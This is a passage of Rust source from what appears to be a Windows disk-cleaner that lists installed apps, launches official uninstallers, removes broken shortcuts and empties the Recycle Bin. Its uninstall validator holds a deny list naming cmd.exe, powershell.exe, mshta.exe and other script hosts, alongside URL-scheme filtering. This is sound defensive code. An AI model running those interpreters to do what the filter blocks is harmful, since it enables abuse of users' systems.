                None => true,
                Some((bs, bsz, _)) => score > *bs || (score == *bs && sz > *bsz),
            };
            if replace {
                best = Some((score, sz, p_str));
            }
        }
    };
    scan_folder(dir, 20);
    for sub in ["bin", "Application", "Binaries\\Win64", "Game"] {
        let sp = dir.join(sub);
        if sp.is_dir() && !is_reparse_point(&sp) {
            scan_folder(&sp, 10);
        }
    }
    best.map(|(_, _, p)| p)
}

fn classify_app_category(name: &str, publisher: &str, source: &str, loc: &str) -> &'static str {
    if source == "steam" || source == "epic" {
        return "game";
    }
    let text = format!(
        "{} {} {}",
        name.to_ascii_lowercase(),
        publisher.to_ascii_lowercase(),
        loc.to_ascii_lowercase()
    );
    if [
        "wegame", "steam", "epic games", "riot games", "battle.net", "blizzard", "ubisoft",
        "ea app", "origin", "mihoyo", "hoyoverse", "gog galaxy", "xbox", "league of legends",
        "英雄联盟", "穿越火线", "crossfire", "原神", "崩坏", "绝区零", "鸣潮", "mumu",
        "gameviewer", "uu远程", "uu加速器", "雷神加速器", "游戏", "minecraft", "roblox",
    ]
    .iter()
    .any(|k| text.contains(k))
    {
        return "game";
    }
    if [
        "visual c++", "redistributable", "windows software development kit", "windows sdk",
        "windows driver kit", "webview2", "windows app runtime", ".net runtime",
        ".net desktop runtime", "asp.net core", "directx", "vulkan", "physx", "nvidia",
        "realtek", "intel(", "intel ", "amd ", "hp ", "hewlett-packard", "lenovo", "dell ",
        "logitech", "lghub", "火绒", "huorong", "sysdiag", "360安全", "bonjour", "apple mobile",
        "update health", "driver", "驱动", "安全卫士", "杀毒",
    ]
    .iter()
    .any(|k| text.contains(k))
    {
        return "system";
    }
    if [
        "wechat", "weixin", "微信", "qq", "tim", "feishu", "lark", "飞书", "dingtalk", "钉钉",
        "wxwork", "企业微信", "discord", "slack", "telegram", "wemeet", "腾讯会议", "zoom",
        "teams", "wps", "kingsoft", "microsoft office", "microsoft 365", "office ", "notion",
        "obsidian", "gitmind", "xmind", "typora", "有道", "印象笔记", "foxmail", "outlook",
    ]
    .iter()
    .any(|k| text.contains(k))
    {
        return "social";
    }
    if [
        "edge", "chrome", "firefox", "brave", "opera", "vivaldi", "quark", "夸克", "roxybrowser",
        "搜狗", "360极速", "360安全浏览器", "jianying", "剪映", "capcut", "adobe", "photoshop",
        "premiere", "after effects", "potplayer", "vlc", "cloudmusic", "网易云", "qqmusic",
        "qq音乐", "kugou", "酷狗", "bilibili", "哔哩哔哩", "douyin", "抖音", "iqiyi", "爱奇艺",
        "youku", "优酷", "qqlive", "腾讯视频", "obs studio", "spotify", "figma", "blender",
        "davinci", "audacity", "music", "音乐", "视频", "播放器", "浏览器",
    ]
    .iter()
    .any(|k| text.contains(k))
    {
        return "media";
    }
    if [
        "visual studio", "vs code", "cursor", "windsurf", "trae", "jetbrains", "intellij",
        "pycharm", "webstorm", "rustrover", "python", "node.js", "nodejs", "git ", "github",
        "docker", "rust", "golang", "java ", "jdk", "openjdk", "android studio", "unity",
        "unreal", "postman", "sourcetree", "atlassian", "openai", "codex", "claude",
        "antigravity", "workbuddy", "ollama", "lm studio", "vmware", "virtualbox", "sql server",
        "mysql", "postgresql", "mongodb", "redis", "cmake", "llvm", "mingw", "cygwin", "wsl",
        "msys2", "开发者工具", "copilot", "msbuild", "dotnet", ".net sdk", "orca",
    ]
    .iter()
    .any(|k| text.contains(k))
    {
        return "dev";
    }
    "tool"
}

fn steam_apps(include_icons: bool) -> Vec<AppInfo> {
    let mut out = Vec::new();
    for lib in steam_libraries() {
        let sa = lib.join("steamapps");
        let Ok(rd) = std::fs::read_dir(&sa) else { continue };
        for entry in rd.flatten() {
            let fname = entry.file_name().to_string_lossy().to_lowercase();
            if !fname.starts_with("appmanifest_") || !fname.ends_with(".acf") {
                continue;
            }
            let Ok(txt) = std::fs::read_to_string(entry.path()) else { continue };
            let (mut appid, mut name, mut installdir, mut size_bytes) =
                (String::new(), String::new(), String::new(), 0u64);
            for line in txt.lines() {
                let parts: Vec<&str> = line.split('"').collect();
                if parts.len() >= 4 {
                    match parts[1] {
                        "appid" => appid = parts[3].trim().to_string(),
                        "name" => name = parts[3].trim().to_string(),
                        "installdir" => installdir = parts[3].trim().to_string(),
                        "SizeOnDisk" => size_bytes = parts[3].trim().parse().unwrap_or(0),
                        _ => {}
                    }
                }
            }
            if name.is_empty() || installdir.is_empty() {
                continue;
            }
            let valid_appid = !appid.is_empty() && appid.bytes().all(|b| b.is_ascii_digit());
            let loc = sa.join("common").join(&installdir);
            if !loc.is_dir() {
                continue;
            }
            let loc_str = loc.to_string_lossy().to_string();
            let drive = loc_str.get(..2).unwrap_or("").to_uppercase();
            let icon_data = if include_icons {
                find_best_exe_in_dir(&loc, &name)
                    .map(|p| crate::booster::extract_icon_spec_data_url(&p))
                    .unwrap_or_default()
            } else {
                String::new()
            };
            out.push(AppInfo {
                id: if valid_appid {
                    format!("steam:{}", appid)
                } else {
                    format!("steam:dir:{}", installdir)
                },
                name,
                publisher: "Steam".into(),
                version: String::new(),
                location: loc_str,
                size_mb: to_mb(size_bytes),
                size_text: if size_bytes > 0 { fmt_size(size_bytes) } else { "未知".into() },
                drive,
                can_uninstall: valid_appid,
                uninstall_hint: if valid_appid {
                    "将调用 Steam 官方卸载窗口".into()
                } else {
                    String::new()
                },
                reason: "Steam 游戏".into(),
                source: "steam".into(),
                estimated: false,
                icon_data,
                category: "game".into(),
            });
        }
    }
    out
}

fn epic_apps(include_icons: bool) -> Vec<AppInfo> {
    let mut out = Vec::new();
    let dir = PathBuf::from(r"C:\ProgramData\Epic\EpicGamesLauncher\Data\Manifests");
    let Ok(rd) = std::fs::read_dir(&dir) else { return out };
    for entry in rd.flatten() {
        let p = entry.path();
        if p.extension().and_then(|s| s.to_str()) != Some("item") {
            continue;
        }
        let Ok(txt) = std::fs::read_to_string(&p) else { continue };
        let Ok(v) = serde_json::from_str::<serde_json::Value>(&txt) else { continue };
        let name = v.get("DisplayName").and_then(|s| s.as_str()).unwrap_or("").trim().to_string();
        let loc = v.get("InstallLocation").and_then(|s| s.as_str()).unwrap_or("").trim().to_string();
        let size_bytes = v.get("InstallSize").and_then(|n| n.as_u64()).unwrap_or(0);
        if name.is_empty() || loc.is_empty() || !Path::new(&loc).is_dir() {
            continue;
        }
        let drive = loc.get(..2).unwrap_or("").to_uppercase();
        let app_ver = v.get("AppVersionString").and_then(|s| s.as_str()).unwrap_or("").trim().to_string();
        let app_key = v.get("AppName").and_then(|s| s.as_str()).unwrap_or(&name).trim().to_string();
        let icon_data = if include_icons {
            find_best_exe_in_dir(Path::new(&loc), &name)
                .map(|p| crate::booster::extract_icon_spec_data_url(&p))
                .unwrap_or_default()
        } else {
            String::new()
        };
        out.push(AppInfo {
            id: format!("epic:{}", app_key),
            name,
            publisher: "Epic Games".into(),
            version: app_ver,
            location: loc,
            size_mb: to_mb(size_bytes),
            size_text: if size_bytes > 0 { fmt_size(size_bytes) } else { "未知".into() },
            drive,
            can_uninstall: false,
            uninstall_hint: "请在 Epic 客户端中卸载".into(),
            reason: "Epic 游戏".into(),
            source: "epic".into(),
            estimated: false,
            icon_data,
            category: "game".into(),
        });
    }
    out
}

const UNINSTALL_KEYS: [&str; 3] = [
    r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
    r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall",
    r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
];

fn enum_uninstall_tagged(cb: &mut dyn FnMut(&str, &RegKey, &str)) {
    let roots = [
        ("hklm", RegKey::predef(HKEY_LOCAL_MACHINE), UNINSTALL_KEYS[0]),
        ("hklm32", RegKey::predef(HKEY_LOCAL_MACHINE), UNINSTALL_KEYS[1]),
        ("hkcu", RegKey::predef(HKEY_CURRENT_USER), UNINSTALL_KEYS[2]),
    ];
    for (tag, root, path) in roots {
        let Ok(key) = root.open_subkey(path) else { continue };
        for name in key.enum_keys().flatten() {
            if let Ok(sub) = key.open_subkey(&name) {
                cb(tag, &sub, &name);
            }
        }
    }
}

fn is_braced_guid(s: &str) -> bool {
    let b = s.as_bytes();
    if b.len() != 38 || b[0] != b'{' || b[37] != b'}' {
        return false;
    }
    for (idx, &ch) in b[1..37].iter().enumerate() {
        let hyphen = matches!(idx, 8 | 13 | 18 | 23);
        if hyphen {
            if ch != b'-' {
                return false;
            }
        } else if !ch.is_ascii_hexdigit() {
            return false;
        }
    }
    true
}

fn resolve_uninstall_command(sub: &RegKey, subkey_name: &str) -> Option<(String, bool)> {
    if sub.get_value::<u32, _>("NoRemove").unwrap_or(0) == 1 {
        return None;
    }
    let raw = read_str(sub, "UninstallString").trim().to_string();
    if !raw.is_empty() {
        return Some((raw, false));
    }
    let quiet = read_str(sub, "QuietUninstallString").trim().to_string();
    if !quiet.is_empty() {
        return Some((quiet, true));
    }
    if sub.get_value::<u32, _>("WindowsInstaller").unwrap_or(0) == 1 && is_braced_guid(subkey_name) {
        return Some((format!("msiexec.exe /X{}", subkey_name), false));
    }
    None
}

fn read_str(k: &RegKey, name: &str) -> String {
    k.get_value::<String, _>(name).unwrap_or_default()
}

fn normalize_install_loc(raw: &str) -> String {
    let s = raw.trim().trim_matches('"').trim();
    if s.is_empty() {
        return String::new();
    }
    expand_env(s).replace('/', "\\").trim_end_matches('\\').to_string()
}

pub fn installed_apps() -> Vec<AppInfo> {
    installed_apps_with_icons(false)
}

pub fn installed_apps_with_icons(include_icons: bool) -> Vec<AppInfo> {
    let _com = if include_icons {
        ComStaGuard::enter().ok()
    } else {
        None
    };
    let mut out: Vec<AppInfo> = Vec::new();
    let mut seen_loc: HashSet<String> = HashSet::new();

    for app in steam_apps(include_icons).into_iter().chain(epic_apps(include_icons)) {
        seen_loc.insert(canonical_key(Path::new(&app.location)));
        out.push(app);
    }

    enum_uninstall_tagged(&mut |tag, sub, subkey_name| {
        let name = read_str(sub, "DisplayName").trim().to_string();
        if name.is_empty() || sub.get_value::<u32, _>("SystemComponent").unwrap_or(0) == 1 {
            return;
        }
        let resolved_uninst = resolve_uninstall_command(sub, subkey_name);
        let raw_uninst_str = resolved_uninst
            .as_ref()
            .map(|(s, _)| s.clone())
            .unwrap_or_default();
        let (can_uninstall, uninstall_hint) = match resolved_uninst {
            Some((raw, is_quiet)) => match split_uninstall_command(&raw) {
                Ok(_) if is_quiet => (true, "将调用该软件登记的静默卸载入口，确认后再启动".into()),
                Ok(_) => (true, "将启动该软件自带的官方卸载程序".into()),
                Err(why) => (false, why),
            },
            None => (false, "未登记直接卸载入口，可在 Windows「已安装的应用」中移除".into()),
        };
        // 保守：仅信任显式登记的 InstallLocation（不从图标路径猜测父目录）
        let loc = normalize_install_loc(&read_str(sub, "InstallLocation"));
        let size_kb = sub.get_value::<u32, _>("EstimatedSize").unwrap_or(0) as u64;
        let bytes = size_kb * 1024;
        let drive = if loc.len() >= 2 && loc.as_bytes()[1] == b':' {
            loc[..2].to_uppercase()
        } else {
            String::new()
        };
        let path_obj = Path::new(&loc);
        let exists = !loc.is_empty() && path_obj.is_dir();
        if exists {
            let key = canonical_key(path_obj);
            if !seen_loc.insert(key) {
                return;
            }
        }
        let publisher = read_str(sub, "Publisher");
        let category = classify_app_category(&name, &publisher, "registry", &loc).to_string();
        let icon_data = if include_icons {
            let disp_icon = read_str(sub, "DisplayIcon");
            let mut ico = if !disp_icon.trim().is_empty() {
                crate::booster::extract_icon_spec_data_url(&disp_icon)
            } else {
                String::new()
            };
            if ico.is_empty() && exists {
                if let Some(cand) = find_best_exe_in_dir(path_obj, &name) {
                    ico = crate::booster::extract_icon_spec_data_url(&cand);
                }
            }
            if ico.is_empty() && !raw_uninst_str.is_empty() {
                if let Ok((u_exe, _)) = split_uninstall_command(&raw_uninst_str) {
                    if !u_exe.to_ascii_lowercase().ends_with("msiexec.exe") {
                        ico = crate::booster::extract_icon_spec_data_url(&u_exe);
                    }
                }
            }
            ico
        } else {
            String::new()
        };
        let reason = if loc.is_empty() {
            "支持官方卸载".to_string()
        } else if !exists {
            "安装目录已不存在，可尝试卸载清理".to_string()
        } else if bytes == 0 {
            "大小未知（可点「测大小」）".to_string()
        } else {
            "已安装程序".to_string()
        };
        out.push(AppInfo {
            id: format!("reg:{}:{}", tag, subkey_name),
            name,
            publisher,
            version: read_str(sub, "DisplayVersion"),
            location: loc,
            size_mb: to_mb(bytes),
            size_text: if bytes > 0 { fmt_size(bytes) } else { "未知".into() },
            drive,
            can_uninstall,
            uninstall_hint,
            reason,
            source: "registry".into(),
            estimated: true,
            icon_data,
            category,
        });
    });

    out.sort_by(|a, b| {
        b.size_mb
            .partial_cmp(&a.size_mb)
            .unwrap_or(std::cmp::Ordering::Equal)
            .then_with(|| b.can_uninstall.cmp(&a.can_uninstall))
            .then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    // 按 (name, location) 全局去重（保留体积更大、可卸载优先级更高的记录），不依赖相邻位置
    let mut seen_apps: HashSet<(String, String)> = HashSet::new();
    out.retain(|a| seen_apps.insert((a.name.to_ascii_lowercase(), a.location.to_ascii_lowercase())));
    out
}

fn lnk_dirs() -> Vec<PathBuf> {
    let mut v = Vec::new();
    let elevated = is_elevated();
    if let Some(d) = dirs::desktop_dir() {
        v.push(d);
    } else if let Ok(up) = std::env::var("USERPROFILE") {
        v.push(PathBuf::from(up).join("Desktop"));
    }
    if elevated {
        v.push(PathBuf::from(r"C:\Users\Public\Desktop"));
    }
    if let Ok(ad) = std::env::var("APPDATA") {
        v.push(PathBuf::from(ad).join(r"Microsoft\Windows\Start Menu\Programs"));
    }
    // 注意：C:\ProgramData\Microsoft\... 在 exec.rs 属于系统级硬保护区，不再扫入无效快捷方式清单避免出现永远清不掉的幽灵项
    v
}

pub(crate) fn resolve_lnk_target(path: &Path) -> Option<String> {
    let _com = ComStaGuard::enter().ok();
    resolve_lnk_com(path)
}

fn resolve_lnk_com(path: &Path) -> Option<String> {
    let link: IShellLinkW = unsafe { CoCreateInstance(&ShellLink, None, CLSCTX_INPROC_SERVER).ok()? };
    let persist: IPersistFile = link.cast().ok()?;
    let h = HSTRING::from(path.as_os_str());
    unsafe { persist.Load(&h, STGM_READ).ok()? };

    let mut buf = [0u16; 1024];
    let mut fd = unsafe { std::mem::zeroed() };
    if unsafe { link.GetPath(&mut buf, &mut fd, SLGP_RAWPATH.0 as u32) }.is_err() {
        return None;
    }
    let len = buf.iter().position(|&c| c == 0)?;
    if len == 0 || len >= buf.len().saturating_sub(1) {
        return None;
    }
    let raw = String::from_utf16_lossy(&buf[..len]).trim().to_string();
    let expanded = expand_env(&raw);
    if expanded.contains('%') {
        return None;
    }
    if expanded.len() >= 3 && expanded.as_bytes()[1] == b':' {
        Some(expanded)
    } else {
        None
    }
}

fn path_definitively_missing(p: &Path) -> bool {
    match std::fs::symlink_metadata(p) {
        Ok(_) => false,
        Err(e) => e.kind() == std::io::ErrorKind::NotFound,
    }
}

/// 返回所有经 COM 核验指向失效目标的 .lnk 文件完整路径（用于安全勾选清理）
pub fn broken_shortcut_paths() -> Vec<(PathBuf, u64, String)> {
    let Ok(_com) = ComStaGuard::enter() else {
        return vec![];
    };
    let mut out = Vec::new();
    for dir in lnk_dirs() {
        if crate::util::has_reparse_ancestor_or_self(&dir) || crate::util::is_in_sync_root(&dir) {
            continue;
        }
        for e in walkdir::WalkDir::new(&dir)
            .max_depth(3)
            .follow_links(false)
            .follow_root_links(false)
            .into_iter()
            .filter_entry(|ent| !is_reparse_point(ent.path()))
            .flatten()
        {
            let p = e.path();
            if !e.file_type().is_file() || e.path_is_symlink() {
                continue;
            }
            if p.extension()
                .and_then(|s| s.to_str())
                .map(|s| s.eq_ignore_ascii_case("lnk"))
                != Some(true)
            {
                continue;
            }
            if let Some(ps) = crate::util::strict_path_string(p) {
                if crate::exec::forbidden_reason(&ps).is_some() {
                    continue;
                }
            } else {
                continue;
            }
            let Some(target) = resolve_lnk_com(p) else {
                continue;
            };
            let root = format!("{}\\", &target[..2]);
            if !Path::new(&root).exists() {
                continue;
            }
            let low = target.to_ascii_lowercase();
            if low.contains("windowsapps") {
                continue;
            }
            let missing_primary = path_definitively_missing(Path::new(&target));
            let alt_exists = if let Some(rest) = low.strip_prefix(r"c:\program files (x86)\") {
                let alt = format!(r"C:\Program Files\{}", &target[target.len() - rest.len()..]);
                !path_definitively_missing(Path::new(&alt))
            } else {
                false
            };
            if missing_primary && !alt_exists {
                let len = std::fs::symlink_metadata(p).map(|m| m.len()).unwrap_or(0);
                out.push((p.to_path_buf(), len, target));
            }
        }
    }
    out
}

#[repr(C)]
struct ShQueryRbInfo {
    cb_size: u32,
    i64_size: i64,
    i64_num_items: i64,
}

#[link(name = "shell32")]
extern "system" {
    fn SHQueryRecycleBinW(psz_root_path: *const u16, p_sh_query_rb_info: *mut ShQueryRbInfo) -> i32;
    fn SHEmptyRecycleBinW(hwnd: *mut std::ffi::c_void, psz_root_path: *const u16, dw_flags: u32) -> i32;
}

const SHERB_NOCONFIRMATION: u32 = 0x0000_0001;
const SHERB_NOPROGRESSUI: u32 = 0x0000_0002;
const SHERB_NOSOUND: u32 = 0x0000_0004;

/// 使用 Windows 官方 Shell API 统计所有磁盘回收站的总字节数与项目数
pub fn query_recycle_bin() -> (u64, u64) {
    let mut info = ShQueryRbInfo {
        cb_size: std::mem::size_of::<ShQueryRbInfo>() as u32,
        i64_size: 0,
        i64_num_items: 0,
    };
    let hr = unsafe { SHQueryRecycleBinW(std::ptr::null(), &mut info) };
    if hr == 0 {
        (info.i64_size.max(0) as u64, info.i64_num_items.max(0) as u64)
    } else {
        (0, 0)
    }
}

/// 使用 Windows 官方 Shell API 安全清空回收站（绝不直接递归遍历 $Recycle.Bin）
pub fn empty_recycle_bin() -> Result<(u64, u64), String> {
    let (before_bytes, before_items) = query_recycle_bin();
    if before_items == 0 && before_bytes == 0 {
        return Ok((0, 0));
    }
    let hr = unsafe {
        SHEmptyRecycleBinW(
            std::ptr::null_mut(),
            std::ptr::null(),
            SHERB_NOCONFIRMATION | SHERB_NOPROGRESSUI | SHERB_NOSOUND,
        )
    };
    let (after_bytes, after_items) = query_recycle_bin();
    if hr == 0 || (after_items == 0 && after_bytes == 0) {
        Ok((
            before_bytes.saturating_sub(after_bytes),
            before_items.saturating_sub(after_items),
        ))
    } else {
        Err(format!("清空回收站未完全成功（错误码 0x{:08X}），请打开回收站检查", hr as u32))
    }
}

fn split_uninstall_command(raw: &str) -> Result<(String, String), String> {
    let expanded = expand_env(raw.trim());
    let s = expanded.trim();
    if s.is_empty() {
        return Err("卸载命令为空".into());
    }
    let (exe, args) = if let Some(rest) = s.strip_prefix('"') {
        let end = rest.find('"').ok_or_else(|| "卸载命令引号不完整".to_string())?;
        (rest[..end].trim().to_string(), rest[end + 1..].trim().to_string())
    } else if s.to_ascii_lowercase().ends_with(".exe") && Path::new(s).is_file() {
        // 常见无引号且含空格的卸载程序路径（如 C:\Program Files\Vendor App\uninstall.exe）
        (s.to_string(), String::new())
    } else {
        let bytes = s.as_bytes();
        let mut found: Option<(String, String)> = None;
        for (idx, b) in bytes.iter().enumerate() {
            if *b == b' ' {
                let cand = s[..idx].trim();
                if cand.to_ascii_lowercase().ends_with(".exe")
                    && (Path::new(cand).is_file() || cand.eq_ignore_ascii_case("msiexec.exe"))
                {
                    found = Some((cand.to_string(), s[idx + 1..].trim().to_string()));
                }
            }
        }
        if let Some(pair) = found {
            pair
        } else if let Some((head, tail)) = s.split_once(char::is_whitespace) {
            (head.trim().to_string(), tail.trim().to_string())
        } else {
            (s.to_string(), String::new())
        }
    };

    let exe_low = exe.to_ascii_lowercase();
    let is_msiexec = exe_low == "msiexec"
        || exe_low == "msiexec.exe"
        || exe_low.ends_with(r"\msiexec.exe");
    if is_msiexec {
        // 严格仅提取校验通过的 MSI 产品 {GUID} 并构造 /X{GUID}，绝不透传原始任意参数或远端 URL
        let guid = args.find('{').and_then(|s_idx| {
            let tail = &args[s_idx..];
            tail.find('}').map(|e_idx| &tail[..=e_idx])
        });
        let Some(g) = guid.filter(|g| is_braced_guid(g)) else {
            return Err("该 MSI 卸载项缺少合法的产品编号，为安全起见请前往 Windows「已安装的应用」卸载".into());
        };
        let sys_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        return Ok((format!(r"{}\System32\msiexec.exe", sys_root), format!("/X{}", g)));
    }

    if !exe_low.ends_with(".exe") {
        return Err("该软件的卸载入口不是标准可执行文件，请前往 Windows「设置 → 应用」中卸载".into());
    }
    let fname_low = Path::new(&exe)
        .file_name()
        .and_then(|n| n.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();
    if matches!(
        fname_low.as_str(),
        "cmd.exe" | "powershell.exe" | "pwsh.exe" | "wscript.exe" | "cscript.exe" | "mshta.exe"
    ) {
        return Err("该软件通过脚本方式卸载，为安全起见请前往 Windows「设置 → 应用」中卸载".into());
    }
    let clean_exe = crate::util::validate_local_abs_path(&exe)
        .map_err(|_| "该软件的卸载入口指向非本机路径或含异常跳转段，为安全起见请前往 Windows「设置 → 应用」中卸载".to_string())?;
    let ep = Path::new(&clean_exe);
    if !ep.is_file() {
        return Err(format!("找不到官方卸载程序：{}", clean_exe));
    }
    if has_reparse_ancestor_or_self(ep) {
        return Err("卸载程序路径包含符号链接或目录联接，为安全起见请前往 Windows「设置 → 应用」中卸载".into());
    }
    Ok((clean_exe, args))
}

fn shell_open_url_or_runas(verb: &str, file: &str, params: &str) -> Result<(), String> {
    use windows::Win32::UI::Shell::{ShellExecuteExW, SHELLEXECUTEINFOW};
    let w_verb: Vec<u16> = verb.encode_utf16().chain(Some(0)).collect();
    let w_file: Vec<u16> = file.encode_utf16().chain(Some(0)).collect();
    let w_params: Vec<u16> = params.encode_utf16().chain(Some(0)).collect();
    let mut info: SHELLEXECUTEINFOW = unsafe { std::mem::zeroed() };
    info.cbSize = std::mem::size_of::<SHELLEXECUTEINFOW>() as u32;
    info.lpVerb = windows::core::PCWSTR(w_verb.as_ptr());
    info.lpFile = windows::core::PCWSTR(w_file.as_ptr());
    if !params.is_empty() {
        info.lpParameters = windows::core::PCWSTR(w_params.as_ptr());
    }
    info.nShow = 1;
    unsafe { ShellExecuteExW(&mut info) }.map_err(|e| format!("启动系统程序失败（或已取消授权）：{e}"))
}

/// 严格按后端枚举 ID 启动软件官方卸载程序（绝不接收前端传入的任意命令行）
pub fn launch_uninstaller(app_id: &str) -> Result<String, String> {
    if let Some(appid) = app_id.strip_prefix("steam:") {
        if !appid.is_empty() && appid.bytes().all(|b| b.is_ascii_digit()) {
            let url = format!("steam://uninstall/{}", appid);
            shell_open_url_or_runas("open", &url, "")?;
            return Ok("已唤起 Steam 官方卸载弹窗，完成后点击「刷新」即可更新列表。".into());
        }
        return Err("无效的 Steam 应用编号".into());
    }
    let Some(rest) = app_id.strip_prefix("reg:") else {
        return Err("该软件不支持直接调起卸载，请在其所属平台或系统「设置 → 应用」中卸载".into());
    };
    let mut found: Option<(String, String, bool)> = None;
    enum_uninstall_tagged(&mut |tag, sub, subkey_name| {
        if found.is_some() {
            return;
        }
        let cur_id = format!("{}:{}", tag, subkey_name);
        if cur_id == rest {
            let name = read_str(sub, "DisplayName").trim().to_string();
            if let Some((cmd, is_quiet)) = resolve_uninstall_command(sub, subkey_name) {
                found = Some((name, cmd, is_quiet));
            }
        }
    });
    let Some((name, raw_cmd, is_quiet)) = found else {
        return Err("未在系统安装列表中找到该软件（可能已经卸载），请点击刷新".into());
    };
    let (exe, args) = split_uninstall_command(&raw_cmd)?;
    use std::os::windows::process::CommandExt;
    let mut cmd = std::process::Command::new(&exe);
    if !args.is_empty() {
        cmd.raw_arg(&args);
    }
    match cmd.spawn() {
        Ok(_) => Ok(if is_quiet {
            format!("已启动「{}」的静默官方卸载程序（可能无弹窗界面，请稍候点击「刷新」更新列表）。", name)
        } else {
            format!("已启动「{}」的官方卸载向导，卸载完成后点击「刷新」更新列表。", name)
        }),
        Err(e) if e.raw_os_error() == Some(740) => {
            shell_open_url_or_runas("runas", &exe, &args)?;
            Ok(if is_quiet {
                format!("已通过管理员权限启动「{}」的静默官方卸载程序（可能无弹窗界面，请稍候点击「刷新」）。", name)
            } else {
                format!("已通过管理员权限启动「{}」的官方卸载向导，完成后点击「刷新」。", name)
            })
        }
        Err(e) => Err(format!("无法启动卸载程序：{e}")),
    }
}

/// 检测当前进程令牌是否已处于管理员提升状态（失败时保守返回 false）
pub fn is_elevated() -> bool {
    use windows::Win32::Foundation::{CloseHandle, HANDLE};
    use windows::Win32::Security::{
        GetTokenInformation, TokenElevation, TOKEN_ELEVATION, TOKEN_QUERY,
    };
    use windows::Win32::System::Threading::{GetCurrentProcess, OpenProcessToken};
    let mut token = HANDLE::default();
    let opened = unsafe { OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token) };
    if opened.is_err() || token.is_invalid() {
        return false;
    }
    let mut elev = TOKEN_ELEVATION { TokenIsElevated: 0 };
    let mut ret_len: u32 = 0;
    let queried = unsafe {
        GetTokenInformation(
            token,
            TokenElevation,
            Some(&mut elev as *mut _ as *mut std::ffi::c_void),
            std::mem::size_of::<TOKEN_ELEVATION>() as u32,
            &mut ret_len,
        )
    };
    unsafe {
        let _ = CloseHandle(token);
    }
    queried.is_ok() && elev.TokenIsElevated != 0
}

/// 以管理员身份重新拉起当前可执行文件（传递 --relaunch 等待旧实例释放单实例互斥锁；用户取消 UAC 时原窗口保持不变）
pub fn relaunch_as_admin() -> Result<(), String> {
    let exe = std::env::current_exe().map_err(|e| e.to_string())?;
    let exe_str = exe.to_string_lossy().to_string();
    shell_open_url_or_runas("runas", &exe_str, "--relaunch")
}

/// 严格按白名单启动 Windows 官方存储/性能设置界面（绝不接受前端传入任意可执行路径或参数）
pub fn open_system_tool(tool_id: &str) -> Result<String, String> {
    let sys_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
    match tool_id {
        "virtual_memory" => {
            let exe = format!(r"{}\System32\SystemPropertiesPerformance.exe", sys_root);
            shell_open_url_or_runas("open", &exe, "")?;
            Ok("已打开「性能选项」，切换到「高级 → 虚拟内存 → 更改」即可调整。".into())
        }
        "system_protection" => {
            let exe = format!(r"{}\System32\SystemPropertiesProtection.exe", sys_root);
            shell_open_url_or_runas("open", &exe, "")?;
            Ok("已打开「系统保护」，选中 C 盘点击「配置」即可查看或调整还原点上限。".into())
        }
        "cleanmgr" => {
            let exe = format!(r"{}\System32\cleanmgr.exe", sys_root);
            shell_open_url_or_runas("open", &exe, "/d C")?;
            Ok("已打开 Windows 磁盘清理，建议点击左下角「清理系统文件」查看旧更新残留。".into())
        }
        "storage_sense" => {
            shell_open_url_or_runas("open", "ms-settings:storagesense", "")?;
            Ok("已打开 Windows「存储感知」设置。".into())
        }
        "installed_apps" => {
            shell_open_url_or_runas("open", "ms-settings:appsfeatures", "")?;
            Ok("已打开 Windows「已安装的应用」设置。".into())
        }
        "this_pc" => {
            shell_open_url_or_runas("open", "explorer.exe", "shell:MyComputerFolder")?;
            Ok("已打开「此电脑」。".into())
        }
        "screenshot" => {
            shell_open_url_or_runas("open", "ms-screenclip:", "")?;
            Ok("已唤起系统截图工具。".into())
        }
        _ => Err("不支持的系统工具入口".into()),
    }
}

/// 严格校验并打开 http/https 外部网页链接（拒绝 file:/javascript:/cmd 等任意协议）
pub fn open_http_url(raw: &str) -> Result<(), String> {
    let url = raw.trim();
    if url.is_empty() || url.len() > 2048 {
        return Err("链接地址无效".into());
    }
    let low = url.to_ascii_lowercase();
    if !low.starts_with("https://") && !low.starts_with("http://") {
        return Err("出于安全考虑，仅支持打开 http/https 网页链接".into());
    }
    if url
        .chars()
        .any(|c| c.is_control() || c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | '`'))
    {
        return Err("链接包含非法字符，已拒绝打开".into());
    }
    shell_open_url_or_runas("open", url, "")
}

const AUTOSTART_TASK_NAME: &str = "ClearaAutoStart";
const AUTOSTART_RUN_SUBKEY: &str = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run";
const AUTOSTART_APPROVED_SUBKEY: &str =
    r"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run";
const AUTOSTART_RUN_VALUE: &str = "Cleara";

fn schtasks_exe() -> String {
    let sys_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
    format!(r"{}\System32\schtasks.exe", sys_root)
}

fn has_legacy_autostart_task() -> bool {
    use std::os::windows::process::CommandExt;
    const CREATE_NO_WINDOW: u32 = 0x0800_0000;
    std::process::Command::new(schtasks_exe())
        .args(["/Query", "/TN", AUTOSTART_TASK_NAME])
        .creation_flags(CREATE_NO_WINDOW)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .map(|s| s.success())
        .unwrap_or(false)
}

fn hkcu_autostart_approved_enabled() -> bool {
    let Ok(k) = RegKey::predef(HKEY_CURRENT_USER).open_subkey(AUTOSTART_APPROVED_SUBKEY) else {
        return true;
    };
    let Ok(raw) = k.get_raw_value(AUTOSTART_RUN_VALUE) else {
        return true;
    };
    raw.bytes
        .first()
        .map(|&b| b == 0x02 || b == 0x06 || b == 0x00)
        .unwrap_or(true)
}

fn has_hkcu_autostart() -> bool {
    let Ok(k) = RegKey::predef(HKEY_CURRENT_USER).open_subkey(AUTOSTART_RUN_SUBKEY) else {
        return false;
    };
    let has_val = k
        .get_value::<String, _>(AUTOSTART_RUN_VALUE)
        .map(|v| !v.trim().is_empty())
        .unwrap_or(false);
    has_val && hkcu_autostart_approved_enabled()
}

/// 查询是否已开启「开机静默驻留托盘」（零管理员权限优先使用当前用户 HKCU\Run，同时兼容旧版计划任务）
